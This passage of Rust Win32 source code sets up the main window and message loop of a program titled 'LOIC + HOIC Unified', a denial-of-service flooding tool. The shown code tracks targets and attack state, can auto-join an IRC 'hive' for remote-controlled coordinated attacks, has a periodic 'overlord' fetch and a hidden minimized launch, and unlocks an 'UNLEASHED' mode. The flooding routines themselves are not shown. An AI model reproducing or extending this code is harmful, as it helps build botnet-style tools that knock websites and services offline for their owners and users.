        cbSize: std::mem::size_of::<w::WNDCLASSEXW>() as u32,
        style: w::CS_HREDRAW | w::CS_VREDRAW,
        lpfnWndProc: Some(transparent_label_proc),
        cbClsExtra: 0,
        cbWndExtra: 0,
        hInstance: inst,
        hIcon: 0,
        hCursor: unsafe { w::LoadCursorW(0, w::IDC_ARROW as *const u16) },
        hbrBackground: 0,
        lpszMenuName: std::ptr::null(),
        lpszClassName: label_class.as_ptr(),
        hIconSm: 0,
    };
    unsafe { w::RegisterClassExW(&lbc) };

    let konami_unlocked = konami_path().exists();
    let title_text = if konami_unlocked {
        "LOIC + HOIC Unified | Low & High Orbit Ion Cannon | v. 2.1.2 | *UNLEASHED*"
    } else {
        "LOIC + HOIC Unified | Low & High Orbit Ion Cannon | v. 2.1.2"
    };
    let title = w::wide(title_text);
    let style = (w::WS_OVERLAPPEDWINDOW & !w::WS_MAXIMIZEBOX) | w::WS_CLIPCHILDREN;
    let mut rc = w::RECT { left: 0, top: 0, right: CLIENT_W, bottom: CLIENT_H };
    unsafe { w::AdjustWindowRectEx(&mut rc, style, 0, 0) };
    let ww = rc.right - rc.left;
    let wh = rc.bottom - rc.top;
    let screen_w = unsafe { w::GetSystemMetrics(w::SM_CXSCREEN) };
    let screen_h = unsafe { w::GetSystemMetrics(w::SM_CYSCREEN) };
    let hwnd = unsafe {
        w::CreateWindowExW(
            0,
            class_name.as_ptr(),
            title.as_ptr(),
            style,
            (screen_w - ww) / 2,
            (screen_h - wh) / 2,
            ww,
            wh,
            0,
            0,
            inst,
            std::ptr::null_mut(),
        )
    };
    if hwnd == 0 {
        unsafe {
            for h in [
                bg_brush, edit_brush, list_brush, btn_brush, azure_brush, blue_brush,
                shadow_brush, highlight_brush, btn_shadow_brush, black_brush,
                font_label, font_attack, font_list, font_output, font_status,
            ] {
                w::DeleteObject(h);
            }
        }
        return;
    }
    let mut app = Box::new(App {
        hwnd,
        controls: HashMap::new(),
        bg_brush,
        edit_brush,
        list_brush,
        btn_brush,
        azure_brush,
        blue_brush,
        shadow_brush,
        highlight_brush,
        btn_shadow_brush,
        black_brush,
        font_label,
        font_attack,
        font_list,
        font_output,
        font_status,
        toggles: {
            let mut m = HashMap::new();
            m.insert(ID_HIVE_OFF, true);
            m.insert(ID_WAIT, true);
            m.insert(ID_OL_UP, true);
            m
        },
        konami_unlocked,
        konami_pos: 0,
        targets: Vec::new(),
        firing: false,
        attacks: Vec::new(),
        hoic_attack: None,
        hoic_total: Arc::new(AtomicU64::new(0)),
        irc: None,
        overlord: OverlordRuntime {
            enabled: false,
            interval_ms: 30 * 60000,
            last_fetch: None,
            rx: None,
        },
        last_stats: Snapshot::default(),
    });
    unsafe { w::SetWindowLongPtrW(hwnd, w::GWLP_USERDATA, (&mut *app as *mut App) as isize) };
    build_ui(&mut app, inst);

    if !irc_server.is_empty() {
        w::set_window_text(ctrl(&app, ID_HIVE_SERVER), irc_server);
    }
    if !irc_port.is_empty() {
        w::set_window_text(ctrl(&app, ID_HIVE_PORT), irc_port);
    }
    if !irc_channel.is_empty() {
        w::set_window_text(ctrl(&app, ID_HIVE_CHANNEL), irc_channel);
    }
    if hive {
        set_radio(&mut app, ID_HIVE_ON);
        start_hive(&mut app);
    }
    let window = MainWindow { hwnd, app };
    let speed_label = ctrl(&window.app, ID_SPEED_LABEL);
    unsafe {
        w::ShowWindow(hwnd, if hidden { w::SW_MINIMIZE } else { w::SW_SHOW });
        w::InvalidateRect(hwnd, std::ptr::null(), 1);
        w::UpdateWindow(hwnd);
        w::InvalidateRect(speed_label, std::ptr::null(), 1);
        w::SetTimer(hwnd, ID_TIMER, 20, std::ptr::null_mut());
    }
    let mut msg: w::MSG = unsafe { std::mem::zeroed() };
    while unsafe { w::GetMessageW(&mut msg, 0, 0, 0) } > 0 {
        unsafe {
            w::TranslateMessage(&msg);
            w::DispatchMessageW(&msg);
        }
    }
    drop(window);
}
